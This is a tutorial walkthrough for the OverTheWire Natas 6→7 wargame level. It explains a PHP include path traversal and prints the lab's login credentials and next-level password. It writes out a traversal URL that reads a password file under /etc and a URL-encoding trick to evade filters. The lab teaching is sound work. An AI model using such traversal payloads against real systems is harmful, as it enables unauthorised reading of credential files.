---
title: "OverTheWire Natas — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Natas Level 6 → 7."
pubDate: "2024-02-07"
slug: "overTheWire-Natas-Level-6-to-7"
category: "Web"
series: "natas"
seriesOrder: 7
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "lfi-rfi"]
officialUrl: "https://overthewire.org/wargames/natas/natas7.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas7.natas.labs.overthewire.org](http://natas7.natas.labs.overthewire.org)

Credentials: **natas7:bmg8SvU1LizuWjx3y7xkNERkHxGre0GS**

![homepage](/assets/images/natas/level-6-to-7/homepage.jpg)

## Task

The site shows two links (“Home”, “About”). The URL includes a parameter:

```
index.php?page=home
```

Find a way to read the file that stores the password for **natas8**.

## A little bit of Theory

* Many PHP sites use `include`/`require` with a **user-controlled filename** (e.g., `?page=home`).
* If no sanitization is done, you can perform **path traversal** using `../` to climb directories and read files outside the web root.
* On Natas, the next level’s password is usually under:

```
/etc/natas_webpass/<username>
```

**Further reading:**

* <a href="https://owasp.org/www-community/attacks/Path_Traversal" target="_blank" rel="noopener">OWASP: Path Traversal</a>
* <a href="https://www.php.net/manual/en/function.include.php" target="_blank" rel="noopener">PHP: include</a>

## Solution

1. **Inspect the page parameter**

   Current URL pattern:

   ```
   http://natas7.natas.labs.overthewire.org/index.php?page=home
   ```

2. **Traverse to the password file**

   Replace the value of `page` with a traversal path to the natas8 password:

   ```
   http://natas7.natas.labs.overthewire.org/index.php?page=../../../../../../../../../../etc/natas_webpass/natas8
   ```

3. **Read the output**

   The response prints the contents of that file — the password for **natas8**.

![success](/assets/images/natas/level-6-to-7/success.jpg)

## Password

```
xcoXLmzMkoIP9D7hlgPlh9XD7OgLAe5Q
```

**Troubleshooting**

* Shows the normal page again? → Ensure you kept `index.php?page=...` and used enough `../` segments.
* URL-encoding issues? → Try `%2e%2e%2f` instead of `../` if the app blocks the raw dots/slashes.
* 403/404? → Double-check the exact target path: `/etc/natas_webpass/natas8`.

---

**Nice job 🎉** You spotted an include-by-parameter pattern and used path traversal to exfiltrate the next level’s password!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
